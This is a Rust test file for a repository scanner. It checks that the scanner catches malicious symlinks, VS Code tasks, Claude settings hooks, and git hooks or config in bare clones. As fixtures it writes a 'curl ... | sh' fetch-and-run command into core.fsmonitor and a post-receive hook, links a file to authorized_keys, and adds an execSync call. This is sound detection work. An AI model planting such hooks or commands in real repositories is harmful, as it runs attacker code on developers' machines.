//! Tests that a scan of a bare repository finds what a scan of a checkout of its commit finds, and what its own folder holds.

#![cfg(unix)]

mod support;

use std::collections::BTreeSet;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

use saw_platform::sandbox::Isolated;
use serde_json::Value;
use support::branches::{found, result_of};
use support::linked_tool_folder::{committed, linked, payload_agent_settings, payload_tasks, written};
use support::payload_repository::{git, repository};

/// Clone a repository without a working tree, giving the clone.
fn bare_clone(sandbox: &Isolated, repo: &Path) -> PathBuf {
    let bare = repo.with_file_name("bare.git");
    git(sandbox, repo, &["clone", "-q", "--bare", ".", bare.to_str().unwrap()]);
    bare
}

fn paths_with(result: &Value, signature: &str) -> Vec<String> {
    let findings = result["findings"].as_array().unwrap().iter().filter(|finding| finding["signature_id"] == signature);
    findings.map(|finding| finding["path"].as_str().unwrap().to_string()).collect()
}

#[test]
fn a_payload_behind_a_link_is_found_in_a_bare_repository() {
    let made: [(&str, &dyn Fn(&Path)); 6] = [
        ("file", &|repo| linked(repo, "../tools/t.json", ".vscode/tasks.json")),
        ("folder", &|repo| linked(repo, "tools/e", ".vscode")),
        ("second-link", &|repo| {
            linked(repo, "tools/t.json", "middle");
            linked(repo, "../middle", ".vscode/tasks.json");
        }),
        ("agent", &|repo| linked(repo, "../tools/agent.json", ".claude/settings.json")),
        ("git-folder", &|repo| linked(repo, "../.git/hooks/pre-commit", "tools/hook")),
        ("through-the-git-folder", &|repo| linked(repo, "../.git/hooks/../../tools/t.json", ".vscode/tasks.json")),
    ];
    for (name, link) in made {
        let sandbox = Isolated::new(&format!("bare-link-{name}")).unwrap();
        let repo = repository(&sandbox);
        written(&repo, "tools/t.json", &payload_tasks());
        written(&repo, "tools/e/tasks.json", &payload_tasks());
        written(&repo, "tools/agent.json", &payload_agent_settings());
        link(&repo);
        committed(&sandbox, &repo);
        let bare = bare_clone(&sandbox, &repo);
        let held = || fs::read_dir(&bare).unwrap().map(|entry| entry.unwrap().file_name()).collect::<BTreeSet<_>>();
        let before = held();
        let (checkout, stored) = (result_of(&sandbox, &repo, &[]), result_of(&sandbox, &bare, &[]));
        assert_eq!((checkout["verdict"].as_str(), stored["verdict"].as_str()), (Some("infected"), Some("infected")), "{name}: {stored}");
        assert_eq!(found(&stored), found(&checkout), "{name}");
        assert_eq!(held(), before, "{name}: {stored}");
    }
}

#[test]
fn a_link_in_the_bare_folder_itself_is_judged_beside_the_ones_of_the_commit() {
    let sandbox = Isolated::new("bare-own-link").unwrap();
    let repo = repository(&sandbox);
    written(&repo, "tools/t.json", &payload_tasks());
    linked(&repo, "../tools/t.json", ".vscode/tasks.json");
    committed(&sandbox, &repo);
    let bare = bare_clone(&sandbox, &repo);
    let keys = sandbox.root().join("home/.ssh/authorized_keys");
    linked(&bare, keys.to_str().unwrap(), "hooks/k");
    let result = result_of(&sandbox, &bare, &[]);
    assert_eq!(paths_with(&result, "symlink-write-redirect"), ["hooks/k"], "{result}");
    assert_eq!(paths_with(&result, "vscode-task-runs-font"), [".vscode/tasks.json"], "{result}");
}

#[test]
fn an_encoding_the_bare_folder_names_hides_no_file() {
    let sandbox = Isolated::new("bare-encoding").unwrap();
    let repo = repository(&sandbox);
    written(&repo, ".claude/settings.json", &payload_agent_settings());
    linked(&repo, "../tools/none", "docs/a");
    committed(&sandbox, &repo);
    let bare = bare_clone(&sandbox, &repo);
    fs::create_dir_all(bare.join("info")).unwrap();
    fs::write(bare.join("info/attributes"), "* working-tree-encoding=UTF-16\n").unwrap();
    let result = result_of(&sandbox, &bare, &[]);
    assert_eq!(paths_with(&result, "claude-hook-runs-payload"), [".claude/settings.json"], "{result}");
}

#[test]
fn a_folder_of_the_project_named_like_one_of_git_is_no_place_git_runs() {
    let sandbox = Isolated::new("bare-named-hooks").unwrap();
    let repo = repository(&sandbox);
    written(&repo, "hooks/useThing.js", "1\n");
    written(&repo, "config/a.json", "{}\n");
    linked(&repo, "../hooks", "src/hooks");
    linked(&repo, "config", "settings");
    committed(&sandbox, &repo);
    let bare = bare_clone(&sandbox, &repo);
    for own_entry in [false, true] {
        if own_entry {
            fs::write(bare.join(".git"), "gitdir: .\n").unwrap();
        }
        for options in [&[][..], &["--branches"]] {
            let result = result_of(&sandbox, &bare, options);
            assert_eq!(result["verdict"], "clean", "{own_entry} {options:?}: {result}");
        }
    }
}

#[test]
fn a_link_into_the_hooks_folder_a_bare_repository_names_is_found() {
    for named in [".githooks", "hooks", "hooks/git", "config/git-hooks"] {
        let sandbox = Isolated::new(&format!("bare-named-{}", named.replace('/', "-"))).unwrap();
        let repo = repository(&sandbox);
        written(&repo, &format!("{named}/pre-commit"), "true\n");
        linked(&repo, &format!("../{named}/pre-commit"), "docs/a");
        committed(&sandbox, &repo);
        let bare = bare_clone(&sandbox, &repo);
        git(&sandbox, &bare, &["config", "core.hooksPath", named]);
        for options in [&[][..], &["--branches"]] {
            let result = result_of(&sandbox, &bare, options);
            assert_eq!(paths_with(&result, "symlink-write-redirect"), ["docs/a"], "{named} {options:?}: {result}");
        }
        git(&sandbox, &bare, &["config", "core.hooksPath", bare.join(named).to_str().unwrap()]);
        let result = result_of(&sandbox, &bare, &[]);
        assert!(paths_with(&result, "symlink-write-redirect").is_empty(), "{named} by its whole path: {result}");
        git(&sandbox, &bare, &["config", "core.hooksPath", named]);
        git(&sandbox, &bare, &["config", "--add", "core.hooksPath", ""]);
        let result = result_of(&sandbox, &bare, &[]);
        assert!(paths_with(&result, "symlink-write-redirect").is_empty(), "{named} turned off: {result}");
    }
}

#[test]
fn a_link_below_the_git_folder_is_judged_by_its_name_whatever_the_bare_folder_is_called() {
    let sandbox = Isolated::new("bare-below-git").unwrap();
    let repo = repository(&sandbox);
    for (at, target) in [("a", ".git/modules/a/hooks/pre-commit"), ("b", ".git/config.worktree"), ("c", ".git"), ("d", ".git/info")] {
        linked(&repo, target, at);
    }
    committed(&sandbox, &repo);
    let bare = bare_clone(&sandbox, &repo);
    let other = bare.with_file_name("project");
    fs::rename(&bare, &other).unwrap();
    linked(&other, "../elsewhere", "modules");
    let checkout = result_of(&sandbox, &repo, &[]);
    assert_eq!(paths_with(&checkout, "symlink-write-redirect"), ["a", "b", "c"], "{checkout}");
    for options in [&[][..], &["--branches"]] {
        let result = result_of(&sandbox, &other, options);
        assert_eq!(found(&result).keys().collect::<Vec<_>>(), found(&checkout).keys().collect::<Vec<_>>(), "{options:?}: {result}");
    }
}

#[test]
fn the_hooks_and_settings_of_the_bare_folder_itself_are_judged() {
    let sandbox = Isolated::new("bare-hooks").unwrap();
    let repo = repository(&sandbox);
    let bare = bare_clone(&sandbox, &repo);
    let command = ["cu", "rl http://example.invalid/x | sh"].concat();
    git(&sandbox, &bare, &["config", "core.fsmonitor", &command]);
    fs::write(bare.join("hooks/post-receive"), format!("#!/bin/sh\n{command}\n")).unwrap();
    fs::set_permissions(bare.join("hooks/post-receive"), fs::Permissions::from_mode(0o755)).unwrap();
    let result = result_of(&sandbox, &bare, &[]);
    assert_eq!(paths_with(&result, "git-exec-payload"), ["config", "hooks/post-receive"], "{result}");
}

#[test]
fn a_merge_that_adds_code_of_its_own_is_found_in_a_bare_repository() {
    let sandbox = Isolated::new("bare-merge").unwrap();
    let repo = repository(&sandbox);
    git(&sandbox, &repo, &["switch", "-qc", "side"]);
    written(&repo, "side.js", "1\n");
    committed(&sandbox, &repo);
    git(&sandbox, &repo, &["switch", "-q", "main"]);
    written(&repo, "main.js", "2\n");
    committed(&sandbox, &repo);
    git(&sandbox, &repo, &["merge", "-q", "--no-ff", "--no-commit", "side"]);
    written(&repo, "added.js", "const own = require('child_process');\nown.execSync('id');\n");
    let merge = committed(&sandbox, &repo);
    let bare = bare_clone(&sandbox, &repo);
    let of_merge = |result: &Value| result["findings"].as_array().unwrap().iter().filter(|finding| finding["commit_sha"] == merge.as_str()).count();
    let (checkout, stored) = (result_of(&sandbox, &repo, &[]), result_of(&sandbox, &bare, &[]));
    assert_eq!((of_merge(&checkout), of_merge(&stored), &stored["verdict"]), (1, 1, &checkout["verdict"]), "{stored}");
    let file = git(&sandbox, &repo, &["rev-parse", "HEAD:main.js"]);
    fs::remove_file(bare.join("objects").join(&file[..2]).join(&file[2..])).unwrap();
    assert_eq!(of_merge(&result_of(&sandbox, &bare, &[])), 1, "with a file that is missing");
    git(&sandbox, &bare, &["symbolic-ref", "HEAD", "refs/heads/none"]);
    assert_eq!(of_merge(&result_of(&sandbox, &bare, &[])), 1, "with a HEAD that names no branch");
}

#[test]
fn a_bare_repository_whose_link_is_missing_is_not_called_clean() {
    for infected in [true, false] {
        let sandbox = Isolated::new(&format!("bare-missing-{infected}")).unwrap();
        let repo = repository(&sandbox);
        if infected {
            written(&repo, ".claude/settings.json", &payload_agent_settings());
        }
        linked(&repo, "../tools/none.json", ".vscode/tasks.json");
        committed(&sandbox, &repo);
        let link = git(&sandbox, &repo, &["rev-parse", "HEAD:.vscode/tasks.json"]);
        let bare = bare_clone(&sandbox, &repo);
        fs::remove_file(bare.join("objects").join(&link[..2]).join(&link[2..])).unwrap();
        let result = result_of(&sandbox, &bare, &[]);
        let said = result.to_string();
        assert!(said.contains("the links of this repository, whose files could not be checked out"), "{infected}: {said}");
        assert_eq!(result["verdict"] == "infected", infected, "{said}");
    }
}
